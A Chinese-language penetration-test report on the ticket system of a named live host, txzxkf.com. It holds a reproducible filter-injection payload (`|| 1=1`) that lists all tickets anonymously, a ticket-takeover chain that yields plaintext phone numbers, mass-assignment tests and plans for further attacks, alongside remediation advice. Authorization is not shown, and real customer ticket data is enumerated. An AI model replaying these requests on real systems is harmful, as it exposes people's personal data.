# 阶段五：txzxkf.com（38.55.99.8）专攻 —— 访客身份模型与工单越权链

- 日期：2026-12-17（UTC 09:57–10:10）
- 指南：`pentest-stuck-qna`（只读）Q04 接口清单 / Q07 立足点决策 / Q22 未授权面
- 目标：`https://txzxkf.com`（38.55.99.8），出口：本机直连 `123.88.240.169`
- 速率：单线程顺序，间隔 ≥0.4s（≤2.5 req/s）
- 产物：`recon_20261217/phase5/`（脚本、`evidence/`、`findings_phase5.json`）

---

## 1. 摘要

| 编号 | 级别 | 标题 | 状态 |
|---|---|---|---|
| **TX-01** | 高 | 访客端 `GET /api/collections/tickets/records` 的 `filter` 校验可被 `|| 1=1` 注入绕过 → 匿名列出全站工单（6/6，含 5 张真实工单） | 已验证（只读） |
| **TX-02** | 高 | 任意访客可接管 `user_id` 为空的工单（PATCH `user_id`），随后 `POST /api/rcs/privacy/ticket?id=` 返回明文手机号 | 已验证（仅自有测试工单；真实工单未接管） |
| **TX-03** | 中 | 访客对自己工单可任意字段赋值（`admin_note`/`status`/`handled` 等 mass assignment） | 已验证（自有测试工单，已还原/标记） |
| **TX-04** | 低 | PocketBase 默认 `users` 集合保留开放注册；拿到的 JWT 仅能读自身记录，与 RCS 业务未打通 | 已验证并清理 |
| TX-OBS-4 | 信息 | 管理端登录：客户端验证码仅前端校验；全局锁定 `fails=6` 不清零（09:31:40 UTC 已到期，再失败 1 次即再锁 900s） | 观察，未再动登录 |
| TX-OBS-5 | 信息 | PocketBase 版本线索（错误体 `status` 字段 → ≥0.23；`_pb_users_auth_`）、公开 CVE 对照 | 观察 |

**一句话**：tx 的访客/工单体系（`rcs_users` → `tickets` → `messages`，用 `x-rcs-visitor` 记录 id 作为访客身份）存在**过滤表达式注入 + 未绑定工单接管**，匿名即可枚举全站工单并（对未绑定工单）取得明文手机号；管理端 `x-rcs-gate` 鉴权仍有效，未拿到管理员权限。

---

## 2. 访客身份模型（从 `tx_index-CPFBfXs3.js` 还原）

```text
1) POST /api/collections/rcs_users/records
   headers: x-rcs-visitor: <空>  x-rcs-client: web  x-rcs-gate: <空>  x-rcs-epoch: 50
   body: {"nickname":"...","login_type":"qq","session_id":"<32位随机>"}
   → 返回记录 {id: "<15位记录ID>", ...}；这个 id 就是访客令牌（localStorage rcs_user_token）

2) 之后所有访客请求统一带：
   x-rcs-visitor: <rcs_users.id>
   x-rcs-client: web
   x-rcs-gate: <空>
   x-rcs-epoch: <GET /api/rcs/data/epoch 返回的 epoch，当前 50>
   注意：x-rcs-gate 必须存在（即使空值）、x-rcs-epoch 必须为当前值；
         缺 epoch → 409 STALE_DATA_EPOCH；缺 visitor 头 → 部分写入 400。

3) 访客可访问的集合（实测）：tickets、messages、rcs_users（仅单条自身）
   其余（rcs_uploads/rcs_visits/rcs_replies/rcs_notes/rcs_settings/rcs_admins）一律 401/403。
   控制台/管理端 `x-rcs-gate` 为空/伪造时所有 /api/rcs/* 管理接口 401。
```

证据：`evidence/tx_visitor_create.json`、`evidence/tx_visitor_read_probe.json`、`evidence/tx_visitor_ticket_flow.json`。

---

## 3. 发现详情

### TX-01（高）工单列表 filter 注入：匿名读取全站工单

- 接口：`GET /api/collections/tickets/records?perPage=50&filter=<expr>`
- 请求头：`x-rcs-visitor: wvnj5nfobf3u6j2`（本次测试创建的访客记录）、`x-rcs-client: web`、`x-rcs-gate:`（空）、`x-rcs-epoch: 50`
- 机制：网关只校验 `filter` 中"出现 `user_id='<自己的访客id>'`"，没有把过滤条件限制在自有数据上，随后把整段表达式交给 PocketBase 执行；追加 `|| 1=1` 即把范围扩大到全表。

| filter 表达式 | HTTP | 结果 |
|---|---|---|
| `user_id='<V1>'` | 200 | total=1（仅自己工单） |
| `user_id='<V1>' \|\| 1=1` | 200 | **total=6，返回全部 6 张工单**（5 张真实 + 1 张自有测试） |
| `user_id!='<V1>'` / `1=1`（不含自有 id） | 401 | 网关拒绝 |
| `(user_id='<V1>')` | 200 | total=1 |
| `ticket_no~'TK' && user_id='<V1>'` | 200 | total=1 |

泄露字段（全部 6 张）：`id`、`ticket_no`、`status`、`reason`、`user_id`、`contact_phone`（密文 `e1:…`）、`phone_tail`（手机号后 4 位）、`minor_profile`（密文或空）、`screenshot_url`、`owner`（客服记录 ID）、`owner_code`、`owner_name`、`admin_note`（内部备注）、`recharge_amount`、`refund_amount`、`approved_amount`、`last_message_at`、`created`、`handled`、`work_cleared`、`unread_*`。

真实工单概况（未逐条展开隐私，仅统计）：

| 指标 | 值 |
|---|---|
| 预置真实工单数（不含自有 2 张测试单） | 5 |
| `user_id` 为空的真实工单 | **5 / 5**（均可被任意访客接管，见 TX-02） |
| 含加密手机号（`e1:` 密文 + `phone_tail`） | 2 张（`phone_tail=7106`） |
| 有归属客服 `owner` / `owner_code` | 1 张（owner=`uxehcu9sp24loaj`，owner_code=`xnvnnufu`） |
| 含 `admin_note` / `screenshot_url` / `minor_profile` | 0 |
| 时间范围 | 2026-12-15 15:53 → 2026-12-17 04:51 UTC |

证据：`evidence/tx_visitor_filter_injection.json`、`evidence/tx_tickets_leak_full.json`（完整 6 条记录；其中自有测试单手机号为伪造值 13800000000/13900000000，真实单仅为密文与后四位）。

影响：匿名即可枚举全部工单号、原因、状态、分配客服/渠道码、金额、手机号密文+后四位；`admin_note`、`owner_code` 等内部运营字段也一并返回；若后续工单带内部备注、退款金额或截图路径，同样直接暴露。结合 TX-02 可进一步拿到明文手机号。

修复：不要接受客户端传入的原始 `filter` 拼接；由网关强制追加/参数化归属条件（如 PB 规则或 `user_id = @request.auth.id` 的服务端常量）；对 filter 做白名单字段与语法拒绝 `||`/`or`/子查询；或改为专用只读接口只返回当前访客自己的工单。

### TX-02（高）未绑定工单可被任意访客接管，随后明文手机号可被读取

- 正常业务：访客创建工单后由前端再 `PATCH /api/collections/tickets/records/<id>` 写入 `{"user_id":"<访客id>"}` 完成绑定；之后 `POST /api/rcs/privacy/ticket?id=<工单id>` 才会返回 `contact_phone`/`minor_profile` 明文（加密字段 `e1:…` 由服务端用隐私密钥解密）。
- 漏洞：网关允许任意访客 PATCH **`user_id` 为空的任意工单**，未校验"该工单是否由当前访客创建/会话绑定"；把 `user_id` 改成自己的访客 id 即完成接管，原属访客失去访问权。

实测过程（只操作本次创建的两张测试工单，未碰真实工单）：

| 步骤 | 请求 | 结果 |
|---|---|---|
| 1 | 访客 V2 创建工单 T2（`user_id:""`，手机号 13900000000） | 200，T2 id=`93gfmexo7i1099s` |
| 2 | V1 读 T2 | 401 |
| 3 | **V1 `PATCH T2 {"user_id":"<V1>"}`** | **200**（接管成功） |
| 4 | V1 读 T2 | 200（完整工单） |
| 5 | V2 读 T2 | 401（原属访客被踢出） |
| 6 | **V1 `POST /api/rcs/privacy/ticket?id=T2`** | **200 `{"contact_phone":"13900000000","id":"...","minor_profile":""}`（明文手机号）** |
| 7 | 对照：V2 访问 V1 已绑定的 T1 / 任意已绑定工单 | 401 / `{"message":"无权查看"}`（已绑定工单保护正常） |

真实影响路径（已验证机制、未对真实工单执行）：TX-01 给出 5 张真实工单 ID；5 张 `user_id` 均为空 → PATCH 绑定到攻击者访客 → `privacy/ticket` 取明文手机号（其中 2 张当前存有手机号密文）。**本次未对真实工单执行 PATCH/解密，避免改动真实客户数据与归属。**

证据：`evidence/tx_ticket_claim_test.json`、`evidence/tx_visitor_ticket_ownership.json`、`evidence/tx_privacy_unbound_probe.json`。

修复：绑定 `user_id` 必须校验创建凭证（创建时下发一次性 ticket_token / 会话签名，或服务端直接以访客 id 建单并禁止客户端改 `user_id`）；`privacy/ticket` 校验当前访客与该工单的会话关系；禁止客户端修改 `user_id`/`owner`/`owner_code`/`status`/`approved_amount` 等服务端字段。

### TX-03（中）访客对自己工单可任意字段赋值（mass assignment）

- 接口：`PATCH /api/collections/tickets/records/<自有工单>`（带访客头）
- 验证（自有 T2）：`{"admin_note":"zz_probe_massassign"}` → 200 且 `admin_note` 变为 `zz_probe_massassign`；随后还原为空。再 `{"reason":"zz_probe 测试工单（可忽略）","status":"rejected","handled":true}` → 200，状态/处理标记/原因均被客户端改写。
- 可被改写的服务端字段（按响应字段推断并部分实测）：`admin_note`、`status`、`handled`、`reason`、`contact_phone`、`minor_profile`、`screenshot_url`、`recharge_amount`、`refund_amount`、`approved_amount`、`owner`、`owner_code`、`owner_name`、`work_cleared`、`unread_*`、`user_id`。
- 影响：访客可伪造"已驳回/已处理"、修改退款/充值金额、篡改归属客服/渠道码（影响分佣/统计）、写入任意内部备注；若审核/对账逻辑信任这些字段，存在业务欺诈面。
- 修复：PATCH 字段白名单（仅 `contact_phone`/`minor_profile` 等少量允许项）+ 状态机校验；所有金额/状态/归属字段仅在管理端接口修改。

证据：`evidence/tx_ticket_expand_massassign.json`、`evidence/tx_test_ticket_mark.json`。

### TX-04（低）PocketBase 默认 `users` 集合开放注册

- 现象：`POST /api/collections/users/records` 匿名可注册（`{"email":"...","password":"...","passwordConfirm":"..."}` → 200，返回 auth 记录）；`POST /api/collections/users/auth-with-password` → 200 返回 HS256 JWT（payload：`collectionId=_pb_users_auth_`, `type=auth`, `id=<记录id>`, `exp` 30 天）与 record。
- 权限边界：带该 token `GET /api/collections/users/records` 只能看到自己（默认 listRule 自身）；`GET /api/collections` → 403；`/api/collections/{tickets,...}/records` 仍 401；`/api/rcs/*` 用 `x-rcs-gate: <token>` 或 `Authorization: <token>` 均 401。**与 RCS 管理端/访客业务未打通。**
- 其他：`_superusers`/`/_/` 被 nginx 404 阻断；`POST /api/collections/users/auth-methods` 404；`POST /api/collections/rcs_admins/records` 等统一 403 `{"message":"forbidden"}`。
- 影响：默认集合开放注册可被用于垃圾注册/占用邮箱、作为 PocketBase 自带能力被扫描器识别；目前未发现数据或功能影响。
- 清理：测试账户 `4ldog5ws0jvuu09`（`zz_probe_9k2x@example.invalid`）已用其 token `DELETE /api/collections/users/records/4ldog5ws0jvuu09` → **204**，再以原口令 `auth-with-password` → 400 `Failed to authenticate.`。
- 修复：关闭 `users` 集合注册（createRule 置 nil 或删除未使用集合）。

证据：`evidence/tx_users_signup_probe.json`、`evidence/tx_users_auth_probe.json`、`evidence/tx_pb_token_access_probe.json`、`evidence/tx_cleanup_attempts.json`。

### TX-OBS-4（信息）登录防护与锁定状态

- `POST /api/rcs/lock-state`（只读）当前：`{"enabled":true,"fails":6,"lockedUntil":1797499900068}`（= 2026-12-17 09:31:40 UTC，已过期）；由于 `fails=6` 不清零，**此后任何一次失败都会立刻再锁 900 秒**（本轮未调用 `login-submit`，未造成新锁定）。
- 前端登录页有 canvas 验证码、`提交太快了` 等纯客户端校验；phase3 的 4 次 `login-submit` 均未携带验证码且被服务端正常处理 → **服务端未校验验证码**。但因全局 5 次锁 900s 且失败计数不清零，弱口令/爆破仍不可行（继续尝试可能再次把管理员锁在门外，故停止）。
- 建议：验证码改为服务端一次性令牌校验；锁定计数在到期后清零或采用指数退避；锁定按账号+来源细分，避免被单次失败永久拒绝服务。
- 证据：`evidence/tx_gate_xff_injection_probe.json`（lock-state 在脚本首行输出，另 `phase3/tx_login_attempts*.json`）。

### TX-OBS-5（信息）版本线索与公开 CVE 对照

- PocketBase 错误体为 `{"data":{},"message":"...","status":401}`（含 `status` 字段）、`_pb_users_auth_` 默认集合、`auth-methods` 404 → 版本应为 **≥0.23**（2024-11 之后）。
- 2026 年公开 CVE（检索于本轮）：CVE-2026-82410（<0.39.7 的 worker panic DoS，CVSS 8.7，**仅可用性影响**）、CVE-2026-44166（<0.37.4 的 OAuth2 预劫持，需启用 OAuth2 且知晓受害者邮箱；本站未启用 OAuth2）。均非直接接管路径；未取得精确版本，不建议对生产打 DoS。

---

## 4. 本轮排查的负面结果

| 项 | 结果 |
|---|---|
| 静态/源码泄露扫描（16 个 JS `.map` + `/assets/`、`/.git/`、`/.env`、`package.json`、`go.mod`、`Dockerfile`、`nginx.conf`、`backup.zip`、`/api/rcs/{health,version,config,info,ping,debug,status,public,settings}` 等 47 条） | 全部 404；`/assets/` 403；`manifest.json` 200（PWA 清单，仅标题/图标，无秘密）；其余落到 SPA 回退页；**无源码/配置泄露** |
| `x-rcs-gate` 伪造值（`1`/`true`/`null`/`undefined`/`admin`/`0`/`Bearer null`/空） | 全部 401 `登录已失效，请重新登录` |
| `X-Forwarded-For` / `X-Real-IP` 伪造 | `/api/rcs/block-check` 仍返回真实出口 `123.88.240.169`，不信任转发头（phase2 也已验证 XFF 不能绕过鉴权） |
| `links/verify?code=`、`ref/check?code=` 的 SQL/注入探针（`'`、`"`、`%`、`' OR 1=1--` 等） | 响应恒为 400 `缺少 code` 或 404 `这条码没有挂到任何账号上` / 200 `valid:false`，无报错、无时序差异；`xnvnnufu` 码已失效；未发现注入 |
| `privacy/ticket` 对已绑定他人/未绑定真实工单 | V2 访问 V1 工单 → 403 `无权查看`；V1 访问 3 张未绑定真实工单 → 403（未泄露）；不存在 id → 404 `工单不存在`（仅存在性区分，ID 15 位随机不可枚举） |
| 其他集合 filter 注入尝试（`rcs_users`/`rcs_visits`/`rcs_uploads`/`rcs_replies`/`rcs_notes`/`rcs_settings`，带 `|| 1=1` 与 visitor 作用域） | 全部 401；仅 `tickets`/`messages` 对访客开放（`messages` 当前 0 条，`ticket='T1' \|\| 1=1` 仍 total=0） |
| `expand=owner/user_id` | 响应不含 expand 数据（被网关或规则剥离），未泄露 `rcs_admins`/`rcs_users` 关系记录 |
| 管理面端点（`/api/rcs/admins|agents|links/overview|logs|stats|settings`、`/api/collections/rcs_admins/records` 等） | 仍 401/403，本轮未取得管理员会话 |
| 登录接口 | 本轮 **0 次** `login-submit`（避免触发再锁） |

---

## 5. 副作用与清理

| 对象 | 操作 | 状态 |
|---|---|---|
| PocketBase `users` 测试账号 `4ldog5ws0jvuu09`（`zz_probe_9k2x@example.invalid`） | 创建 → 取 token → 越权测试 → DELETE | **已删除（204）**；重新认证 400，确认失效 |
| 访客记录 `wvnj5nfobf3u6j2`（V1，nickname `zz_probe_lhvu`）、`7dhzvvyjownn8lw`（V2） | 按前端流程匿名创建 → 作为访客令牌测试 | DELETE 返回 401（访客无删除权限）；**保留 2 条测试访客记录** |
| 测试工单 T1 `gupwc8nxd7y87t1` / `TK20261217891653`（V1 创建，手机号 13800000000） | 创建、绑定、privacy 解密验证 | DELETE 401；已改为 `reason="zz_probe 测试工单（可忽略）"`、`status="rejected"`、`handled=true` |
| 测试工单 T2 `93gfmexo7i1099s` / `TK20261217027412`（V2 创建，V1 接管，手机号 13900000000） | 用于验证 TX-02 接管链、TX-03 字段赋值（`admin_note` 写入后已还原） | DELETE 401；同样标记为 `zz_probe 测试工单（可忽略）` / `rejected` / `handled=true` |
| 5 张真实工单 | 仅通过 TX-01 过滤注入只读列出（未 PATCH、未绑定、未解密） | 未改动 |
| 管理端登录 | 未调用 `login-submit`；`fails=6` 为 phase3 遗留 | 未造成新锁定 |

> 观察：`POST /api/collections/tickets/records` 带访客头可匿名创建工单，DELETE 被网关拒绝（401），因此测试单无法自行清理。若需彻底清除，需运营方在管理端删除 id `gupwc8nxd7y87t1`、`93gfmexo7i1099s` 及访客记录 `wvnj5nfobf3u6j2`、`7dhzvvyjownn8lw`。

---

## 6. 下一步建议（tx 专攻线）

1. **TX-01/TX-02 修复前先做只读复核**：重新枚举工单（filter 注入）看是否新增含手机号/备注/截图的真实工单；只做统计与密文/后四位，不接管。
2. **messages 面**：当前 `messages` 为 0 条（可能被 epoch 清空）；待有新消息后复测 `filter=ticket='<自有>' || 1=1` 是否同样可越权读取全站聊天内容（同一网关，风险高）。
3. **上传/文件面**：访客 `POST /api/collections/rcs_uploads/records`（multipart `file`）→ 返回 `/api/files/rcs_uploads/<id>/<file>`，测匿名文件读取、类型校验、是否可被 `expand`/filter 列出。
4. **管理端 gate**：`x-rcs-gate` 的签发结构（登录时返回的 `gate`）、`/api/rcs/admins/update`、`/api/rcs/agents/*`、`/api/rcs/links/request|decide` 的越权与 CSRF/epoch 校验；在拿到任意有效 gate 前先做静态还原（JS 已完整可读）。
5. **登录面**：仅在各态明确允许时，用单次候选口令前先确认 `fails=0`（当前 fails=6，先等运营人工清零/或放弃），不要重复 phase3 的锁定副作用。
6. **向运营方的整改清单**：TX-01 过滤注入、TX-02 工单接管、TX-03 mass assignment、TX-04 默认 users 注册、TX-OBS-4 验证码/锁定策略。

---

## 7. 文件清单

| 文件 | 说明 |
|---|---|
| `tx_focus_probe.py` | 指纹/静态泄露/collection 枚举/公开接口只读探测（本轮 88 条请求） |
| `visitor_probe_state.json` | 测试访客 id、测试工单 id（非敏感口令） |
| `evidence/tx_collection_users_rcsadmins.json` | `users` 与 `rcs_admins` 集合行为对照 |
| `evidence/tx_pb_users_post_probe.json` | `POST /api/collections/{zzz,tickets,users}/records` 对照 |
| `evidence/tx_users_signup_probe.json` / `tx_users_auth_probe.json` | 默认 `users` 集合开放注册与登录返回 |
| `evidence/tx_pb_token_access_probe.json` | PB users token 的访问边界 |
| `evidence/tx_gate_xff_injection_probe.json` | lock-state、伪造 gate、XFF、公开接口注入探针 |
| `evidence/tx_visitor_create.json` | 访客创建尝试（缺头时的空 200 对照） |
| `evidence/tx_visitor_read_probe.json` | 访客单条/列表访问边界 |
| `evidence/tx_visitor_ticket_flow.json` | 访客建单 + 首次所有权测试 |
| `evidence/tx_visitor_ticket_ownership.json` | 绑定/跨访客读/隐私接口/越权 PATCH 测试 |
| `evidence/tx_visitor_filter_injection.json` | TX-01 filter 注入各变体 |
| `evidence/tx_tickets_leak_full.json` | 注入返回的 6 条工单完整记录 |
| `evidence/tx_privacy_unbound_probe.json` | privacy/ticket 对未绑定真实工单的 403 对照 |
| `evidence/tx_ticket_claim_test.json` | TX-02 接管链完整证据（V2 建单 → V1 接管 → 明文手机号） |
| `evidence/tx_ticket_expand_massassign.json` | expand 无效 + admin_note 字段赋值/还原 |
| `evidence/tx_visitor_other_collections_probe.json` | 其他集合 filter 注入全部 401 |
| `evidence/tx_test_ticket_mark.json` | 测试工单标记为 rejected/测试 |
| `evidence/tx_cleanup_attempts.json` | PB 用户删除 204 + 工单/访客 DELETE 401 |
